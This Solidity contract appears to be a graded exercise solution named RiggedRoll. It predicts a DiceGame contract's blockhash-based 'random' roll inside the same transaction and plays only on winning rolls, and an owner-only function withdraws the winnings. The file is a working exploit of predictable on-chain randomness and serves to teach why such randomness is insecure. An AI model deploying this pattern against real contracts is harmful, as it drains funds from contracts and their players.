pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    // DiceGame.rollTheDice() needs at least 0.002 ETH per roll
    uint256 public constant ROLL_PRICE = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Lets this contract receive ETH: funding (faucet / owner) and the prize paid by DiceGame
    receive() external payable {}

    /// @notice Predicts the next DiceGame roll and only plays when the roll is a winner (0..5)
    function riggedRoll() external {
        // 1. We must be able to pay for the roll
        uint256 available = address(this).balance;
        if (available < ROLL_PRICE) revert NotEnoughETH(ROLL_PRICE, available);

        // 2. Recompute the "random" number exactly like DiceGame.rollTheDice() does.
        //    Both calls run in the same transaction (same block), so they see the same
        //    previous block hash and the same nonce -> the same roll.
        bytes32 prevHash = blockhash(block.number - 1);
        uint256 nonce = diceGame.nonce();
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), nonce));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   Rigged Roll prediction:", roll);

        // 3. Losing roll: revert, so we never pay the 0.002 ETH for a loss
        if (roll > 5) revert NotWinningRoll(roll);

        // 4. Winning roll: play. DiceGame sends the prize to msg.sender = this contract
        diceGame.rollTheDice{ value: ROLL_PRICE }();
    }

    /// @notice Owner moves ETH (the winnings) from this contract to any address
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool sent, ) = payable(_addr).call{ value: _amount }("");
        require(sent, "Failed to send Ether");
    }
}
